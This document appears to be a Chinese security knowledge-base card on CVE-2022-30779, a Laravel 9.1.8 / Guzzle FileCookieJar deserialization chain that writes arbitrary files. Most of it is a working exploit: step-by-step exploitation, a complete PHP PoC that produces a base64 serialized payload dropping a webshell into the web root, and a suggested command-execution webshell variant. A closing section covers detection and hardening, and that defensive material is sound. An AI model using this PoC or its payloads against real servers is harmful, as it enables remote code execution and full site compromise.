---
id: web-php-deserialization-laravel918-guzzle-filecookiejar-save-file-write
title: Laravel 9.1.8 POP 链：GuzzleHttp FileCookieJar::__destruct 经 save 把伪造 Cookie JSON 写入任意文件拿 WebShell（CVE-2022-30779）
type: scenario
domain: web
path: web/php/deserialization
technique: laravel918-guzzle-filecookiejar-save-arbitrary-file-write
aliases:
- CVE-2022-30779
- Guzzle FileCookieJar 反序列化
- FileCookieJar __destruct save 任意文件写
- SetCookie Expires 写马
- Laravel 9.1.8 反序列化文件写入
tags:
- php
- laravel
- guzzle
- deserialization
- pop-chain
- destruct
- file-write
- webshell
- gadget
cve:
- CVE-2022-30779
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: Laravel 9.1.8
verification:
  verified_by: verifier-V825
  verified_at: '2026-11-15T17:37:27+08:00'
  notes: 已对照原文 content.md 与18图核对：img07 为 CVE-2022-30779 NVD 描述（GuzzleHttp CookieFileCookieJar __destruct）；img08 FileCookieJar::__destruct→save(filename)→file_put_contents；img09 shouldPersist 条件；img10 SetCookie getExpires/getDiscard 读 $data；img11/12 实际写出 info.php（内容 [{"Expires":"<?php phpinfo();?>"}]）并访问执行。卡片原理、PoC、CVE 归属与原文一致；PoC 增补 private $data 声明属兼容性小改。未验证点：未本机复跑。
---

## 一句话结论

Laravel 9.1.8 依赖的 Guzzle 中存在完整 POP 链：`GuzzleHttp\Cookie\FileCookieJar::__destruct()` 调用 `save($this->filename)`，把 `cookies` 数组中 `SetCookie` 的 `data` 数组 `json_encode` 后用 `file_put_contents()` 写入 `filename`；反序列化时控制这两个属性，可向任意可写路径写入内容可控的 JSON 文件，`SetCookie` 的 `Expires` 放入 `<?php ... ?>` 即写成 WebShell（CVE-2022-30779）。

## 原理

- **入口**：`FileCookieJar` 继承 `CookieJar`，析构函数 `__destruct()` 直接执行 `$this->save($this->filename)`；`filename` 与 `cookies` 都是反序列化可控属性。
- **过滤条件**：`save()` 遍历 `$this->cookies`，只有 `CookieJar::shouldPersist($cookie, $this->storeSessionCookies)` 为真的 Cookie 才会进入 `$json[]`。`shouldPersist` 的逻辑是：`$cookie->getExpires() || $allowSessionCookies`，且 `!$cookie->getDiscard()` 时返回 true。
- **内容控制**：`SetCookie::getExpires()` 与 `getDiscard()` 分别返回私有属性 `$data['Expires']` 与 `$data['Discard']`，`$data` 反序列化时完全可控。令 `Expires` 为任意非空字符串（如 PHP 代码）、`Discard` 为 `0`，即可让 `shouldPersist` 返回 true；`toArray()` 也直接返回 `$data`，因此写入文件的内容就是 `json_encode([$data])`。
- **sink**：`save()` 末尾 `\file_put_contents($filename, $jsonStr, \LOCK_EX)`。写入的 JSON 形如 `[{"Expires":"<?php phpinfo();?>"}]`——PHP 解析该文件时会执行其中的 `<?php ... ?>` 段，因此把 `filename` 指向 Web 目录下的 `.php` 文件即获得 WebShell。
- **为什么成立**：整条链不依赖命令执行函数，只需要目标 vendor 中存在 Guzzle（Laravel 常见依赖）且 PHP 进程对目标路径有写权限；`json_encode` 只对双引号/反斜杠转义，不含这些字符的 PHP 短代码会原样落盘。

## 触发条件

- 应用使用 Laravel 9.1.8（或依赖 Guzzle 的同类环境）且存在对攻击者可控数据调用 `unserialize()` 的入口。
- `GuzzleHttp\Cookie\FileCookieJar`、`CookieJar`、`SetCookie` 类可自动加载，未被 `allowed_classes` 白名单排除。
- PHP 进程对写入目标路径有写权限，且目标文件可被 Web 服务器解析（写入 Web 根下 `.php`）。

## 利用步骤

1. 确认目标存在反序列化入口与 Guzzle 依赖。
2. 构造对象图：`FileCookieJar(filename='<web根>/info.php', storeSessionCookies=true, cookies=[SetCookie(data=['Expires'=>'<?php phpinfo();?>','Discard'=>0])])`。
3. `serialize()` 后按入口编码提交，`unserialize` 返回、脚本结束对象析构。
4. `__destruct → save → file_put_contents` 写出 `info.php`，内容为 `[{"Expires":"<?php phpinfo();?>"}]`；访问该文件执行 PHP 代码。

## PoC

```php
<?php
namespace GuzzleHttp\Cookie {
    class SetCookie {
        private static $defaults = [
            'Name' => null, 'Value' => null, 'Domain' => null, 'Path' => '/',
            'Max-Age' => null, 'Expires' => null, 'Secure' => false,
            'Discard' => false, 'HttpOnly' => false
        ];
        private $data;
        function __construct() {
            $this->data['Expires'] = '<?php phpinfo();?>';
            $this->data['Discard'] = 0;
        }
    }
    class CookieJar {
        private $cookies = [];
        private $strictMode;
        function __construct() { $this->cookies[] = new SetCookie(); }
    }
    class FileCookieJar extends CookieJar {
        private $filename;
        private $storeSessionCookies;
        function __construct() {
            parent::__construct();
            $this->filename = "C:/Tools/phpstudy_pro/WWW/laravel9/public/info.php"; // 目标可写路径
            $this->storeSessionCookies = true;
        }
    }
}
namespace {
    echo base64_encode(serialize(new \GuzzleHttp\Cookie\FileCookieJar()));
}
```

原文把输出作为 `vuln` 参数提交，成功在 Web 根写出内容为 `[{"Expires":"<?php phpinfo();?>"}]` 的 `info.php`，访问后执行 `phpinfo()`。

## 变体与关联

- 写入内容随 `SetCookie::$data` 变化：放 `<?php system($_GET[0]);?>` 即命令执行型 WebShell；JSON 结构本身也会落盘，可作为“合法 Cookie 文件”掩护。
- `Expires` 为假且 `storeSessionCookies=true` 时也会持久化（`shouldPersist` 第二个分支），不依赖 Expires 非空；`Discard` 必须为假值。
- 同一 gadget 也可经 `phar://` 元数据触发（如 [[web-php-deserialization-showdoc-new-is-writeable-phar-guzzle-filecookiejar-webshell]] 的 Showdoc 链）；本条是 Laravel 9.1.8 直接反序列化入口下的独立利用。
- 关联：[[web-php-deserialization-laravel918-pendingbroadcast-queue-dispatcher-call-user-func-rce]]（同版本另一条 POP 链，CVE-2022-30778）。

## 检测与防御

- 禁止对用户输入 `unserialize`，改用 JSON；必须使用时用 `allowed_classes` 白名单排除 Guzzle Cookie 全系类。
- 审计：搜索 `__destruct` 中的 `save(`/`file_put_contents(`，关注 `FileCookieJar` 一类“析构自动落盘”的类。
- 检测：请求出现含 `FileCookieJar`、`SetCookie` 的序列化串；Web 根目录异常新增 `.php` 文件（内容为 JSON 数组 + PHP 短代码）；可监控 `file_put_contents` 写入脚本扩展名。
- 加固：升级 Guzzle/Laravel；Web 目录禁止运行时代写脚本文件，写盘目录移出 Web 根并禁止脚本解析。
